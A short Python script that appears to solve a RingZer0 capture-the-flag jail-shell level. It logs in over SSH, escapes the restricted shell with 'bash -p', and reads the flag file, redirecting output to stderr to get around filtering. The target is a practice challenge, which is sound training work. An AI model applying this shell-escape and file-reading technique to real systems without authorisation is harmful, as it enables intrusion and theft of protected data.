#!/usr/bin/env python3
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10218
USER = "level1"
PASSWORD = "level1"


def drain(chan, seconds=0.8):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(4096).decode("utf-8", "replace"))
            end = time.time() + 0.2
        time.sleep(0.05)
    return "".join(chunks)


def send_and_wait(chan, cmd, wait_for=None, seconds=3.0):
    chan.send(cmd + "\n")
    end = time.time() + seconds
    chunks = [f"\n$ {cmd}\n"]
    text = ""
    while time.time() < end:
        while chan.recv_ready():
            part = chan.recv(4096).decode("utf-8", "replace")
            chunks.append(part)
            text += part
            if wait_for and wait_for in text:
                return "".join(chunks)
        time.sleep(0.05)
    return "".join(chunks)


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=120, height=40)
    transcript = [send_and_wait(chan, "", wait_for="Your input:", seconds=5.0)]
    transcript.append(send_and_wait(chan, "bash -p", wait_for="level1@jail-bash", seconds=5.0))
    for cmd in [
        "id >&2",
        "pwd >&2",
        "ls -la /home/level1 >&2",
        "stat /home/level1/flag.txt >&2",
        "wc -c /home/level1/flag.txt >&2",
        "xxd /home/level1/flag.txt >&2",
        "cat /home/level1/flag.txt >&2",
        "/bin/cat /home/level1/flag.txt >&2",
    ]:
        transcript.append(send_and_wait(chan, cmd, wait_for="level1@jail-bash", seconds=5.0))
    chan.close()
    client.close()
    text = "".join(transcript)
    sys.stdout.write(text)
    match = re.search(r"FLAG-[0-9a-fA-F]{32,}", text)
    if not match:
        return 1
    print(f"\nLEVEL1_FLAG={match.group(0)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
